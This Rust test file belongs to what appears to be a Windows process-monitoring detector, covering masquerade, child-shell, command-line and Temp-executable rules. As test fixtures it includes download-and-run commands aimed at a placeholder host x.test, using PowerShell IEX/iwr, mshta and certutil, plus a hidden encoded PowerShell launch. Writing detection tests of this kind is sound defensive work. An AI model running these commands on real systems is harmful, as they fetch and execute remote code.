use sweeploom_core::ProcessSnapshot;

use crate::watch::fixtures::{Bench, Build, out, proc};
use crate::watch::types::Severity;

fn once(processes: &[ProcessSnapshot]) -> Bench {
    let mut bench = Bench::new();
    bench.sample(0, processes);
    bench
}

#[test]
fn masquerade_fires_for_known_names_in_the_wrong_folder() {
    let svchost = proc(10, "svchost.exe", Some(r"%R%\svchost.exe"));
    assert_eq!(
        once(&[svchost]).fired("app.masquerade"),
        Some(Severity::High)
    );
    let chrome = proc(11, "chrome.exe", Some(r"%R%\x\chrome.exe"));
    assert_eq!(
        once(&[chrome]).fired("app.masquerade"),
        Some(Severity::High)
    );
    let near = proc(12, "scvhost.exe", Some(r"%L%\Temp\scvhost.exe"));
    assert_eq!(
        once(&[near]).fired("app.masquerade"),
        Some(Severity::Medium)
    );
    let python = proc(13, "python.exe", Some(r"%R%\x\python.exe"));
    assert_eq!(
        once(&[python]).fired("app.masquerade"),
        Some(Severity::High)
    );
}

#[test]
fn masquerade_stays_quiet_for_the_real_thing_and_common_words() {
    let cases = [
        proc(10, "svchost.exe", Some(r"C:\Windows\System32\svchost.exe")),
        proc(
            11,
            "svchost.exe",
            Some(r"\\?\C:\Windows\System32\svchost.exe"),
        ),
        proc(12, "svchost.exe", None),
        // A process the OS would not let us read can report an empty path.
        proc(18, "conhost.exe", Some("")),
        proc(13, "service.exe", Some(r"%L%\Temp\service.exe")),
        proc(14, "taskhost.exe", Some(r"%L%\Temp\taskhost.exe")),
        proc(15, "explorer.exe", Some(r"C:\Windows\explorer.exe")),
        proc(
            16,
            "python.exe",
            Some(r"C:\Program Files\Blender\4.2\python\bin\python.exe"),
        ),
        proc(
            17,
            "python.exe",
            Some(r"~\src\app\.venv\Scripts\python.exe"),
        ),
    ];
    for case in cases {
        let exe = format!("{:?}", case.exe);
        assert_eq!(once(&[case]).fired("app.masquerade"), None, "{exe}");
    }
}

const WORD: &str = r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE";
const CHROME: &str = r"C:\Program Files\Google\Chrome\Application\chrome.exe";
const CMD: &str = r"C:\Windows\System32\cmd.exe";
const PS: &str = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe";

fn pair(parent: ProcessSnapshot, child: ProcessSnapshot) -> Bench {
    let child = child.child_of(&parent);
    once(&[parent, child])
}

#[test]
fn child_shell_fires_for_documents_browsers_and_script_hosts() {
    let cases = [
        (
            proc(10, "WINWORD.EXE", Some(WORD)),
            proc(11, "cmd.exe", Some(CMD)),
        ),
        (
            proc(
                10,
                "olk.exe",
                Some(r"C:\Program Files\WindowsApps\Microsoft.OutlookForWindows\olk.exe"),
            ),
            proc(11, "powershell.exe", Some(PS)),
        ),
        (
            proc(10, "chrome.exe", Some(CHROME)),
            proc(11, "powershell.exe", Some(PS)),
        ),
        (
            proc(10, "mshta.exe", Some(r"C:\Windows\System32\mshta.exe")),
            proc(11, "powershell.exe", Some(PS)),
        ),
    ];
    for (parent, child) in cases {
        let name = parent.name.clone();
        let bench = pair(parent, child);
        assert_eq!(
            bench.fired("app.child_shell"),
            Some(Severity::High),
            "{name}"
        );
        assert_eq!(
            bench.alerts("app.child_shell")[0].target,
            crate::watch::places::norm_name(&name)
        );
    }
}

#[test]
fn child_shell_stays_quiet_for_windows_helpers_and_native_messaging() {
    let outlook = proc(
        10,
        "OUTLOOK.EXE",
        Some(r"C:\Program Files\Microsoft Office\root\Office16\OUTLOOK.EXE"),
    );
    let openas = proc(
        11,
        "rundll32.exe",
        Some(r"C:\Windows\System32\rundll32.exe"),
    )
    .cmd(
        r"C:\Windows\system32\rundll32.exe C:\Windows\system32\shell32.dll,OpenAs_RunDLL C:\x.pdf",
    );
    assert_eq!(pair(outlook, openas).fired("app.child_shell"), None);
    let excel = proc(
        10,
        "EXCEL.EXE",
        Some(r"C:\Program Files\Microsoft Office\root\Office16\EXCEL.EXE"),
    );
    let print = proc(
        11,
        "rundll32.exe",
        Some(r"C:\Windows\System32\rundll32.exe"),
    )
    .cmd("rundll32 printui.dll,PrintUIEntry");
    assert_eq!(pair(excel, print).fired("app.child_shell"), None);
    let chrome = proc(10, "chrome.exe", Some(CHROME));
    let host = proc(11, "cmd.exe", Some(CMD))
        .cmd("cmd /d /c host.bat chrome-extension://abc/ --parent-window=0");
    assert_eq!(pair(chrome, host).fired("app.child_shell"), None);
    let code = proc(
        10,
        "Code.exe",
        Some(r"%L%\Programs\Microsoft VS Code\Code.exe"),
    );
    assert_eq!(
        pair(code, proc(11, "cmd.exe", Some(CMD))).fired("app.child_shell"),
        None
    );
    assert_eq!(
        once(&[proc(11, "cmd.exe", Some(CMD))]).fired("app.child_shell"),
        None
    );
}

#[test]
fn cmdline_fires_for_download_and_run_and_lures() {
    let iex = proc(10, "powershell.exe", Some(PS))
        .cmd(r#"powershell -c "IEX (iwr https://x.test/a.ps1)""#);
    assert_eq!(once(&[iex]).fired("app.cmdline"), Some(Severity::High));
    let mshta = proc(10, "mshta.exe", Some(r"C:\Windows\System32\mshta.exe"))
        .cmd("mshta http://x.test/a.hta");
    assert_eq!(once(&[mshta]).fired("app.cmdline"), Some(Severity::High));
    let certutil = proc(
        10,
        "certutil.exe",
        Some(r"C:\Windows\System32\certutil.exe"),
    )
    .cmd("certutil -urlcache -f http://x.test/a a.exe");
    assert_eq!(once(&[certutil]).fired("app.cmdline"), Some(Severity::High));
    let explorer = proc(10, "explorer.exe", Some(r"C:\Windows\explorer.exe"));
    let hidden = proc(11, "powershell.exe", Some(PS)).cmd(&format!(
        "powershell -w hidden -enc {}",
        "SQBFAFgA".repeat(8)
    ));
    assert_eq!(
        pair(explorer, hidden).fired("app.cmdline"),
        Some(Severity::High)
    );
}

#[test]
fn cmdline_is_low_or_quiet_for_ide_and_ordinary_use() {
    let code = proc(
        10,
        "Code.exe",
        Some(r"%L%\Programs\Microsoft VS Code\Code.exe"),
    );
    let encoded = proc(11, "powershell.exe", Some(PS))
        .cmd(&format!("powershell -enc {}", "SQBFAFgA".repeat(8)));
    assert_eq!(
        pair(code, encoded).fired("app.cmdline"),
        Some(Severity::Low)
    );
    let file = proc(10, "powershell.exe", Some(PS)).cmd("powershell -File build.ps1");
    assert_eq!(once(&[file]).fired("app.cmdline"), None);
    let curl = proc(10, "curl.exe", Some(r"C:\Windows\System32\curl.exe"))
        .cmd("curl -o x https://x.test/a");
    assert_eq!(once(&[curl]).fired("app.cmdline"), None);
}

#[test]
fn cmdline_evidence_is_redacted() {
    let leak = proc(10, "powershell.exe", Some(PS))
        .cmd("powershell -c IEX (iwr https://x.test/a.ps1?token=abc) --password hunter2");
    let bench = once(&[leak]);
    let text = &bench.alerts("app.cmdline")[0].evidence[0].text;
    assert!(!text.contains("abc") && !text.contains("hunter2"), "{text}");
}

#[test]
fn temp_exe_fires_low_and_medium_with_a_second_signal() {
    let plain = proc(10, "tool.exe", Some(r"%L%\Temp\x\tool.exe")).runtime(90);
    assert_eq!(once(&[plain]).fired("app.temp_exe"), Some(Severity::Low));
    let mut bench = Bench::new();
    bench.sample(0, &[]);
    let odd = proc(10, "tool.exe", Some(r"%L%\Temp\x\tool.exe"))
        .runtime(90)
        .flows(vec![out(50000, "203.0.113.1:4444", "")]);
    bench.sample(5, &[odd]);
    assert_eq!(bench.fired("app.temp_exe"), Some(Severity::Medium));
}

#[test]
fn temp_exe_stays_low_or_quiet_for_installers_young_and_build_output() {
    let young = proc(10, "tool.exe", Some(r"%L%\Temp\x\tool.exe")).runtime(30);
    assert_eq!(once(&[young]).fired("app.temp_exe"), None);
    for exe in [
        r"~\Downloads\rustup-init.exe",
        r"~\Downloads\vs_community.exe",
        r"%L%\Temp\is-AB12.tmp\setup.tmp",
    ] {
        let installer =
            proc(10, "x.exe", Some(exe))
                .runtime(90)
                .flows(vec![out(50000, "203.0.113.1:443", "")]);
        assert_eq!(once(&[installer]).fired("app.temp_exe"), None, "{exe}");
    }
    let go = proc(10, "x.exe", Some(r"%L%\Temp\go-build123\b001\exe\x.exe")).runtime(90);
    assert_eq!(once(&[go]).fired("app.temp_exe"), None);
    let public = proc(10, "tool.exe", Some(r"%L%\Temp\x\tool.exe"))
        .runtime(90)
        .flows(vec![out(50000, "203.0.113.1:443", "")]);
    let mut bench = Bench::new();
    bench.sample(0, &[]);
    bench.sample(5, &[public]);
    assert_eq!(bench.fired("app.temp_exe"), Some(Severity::Low));
}
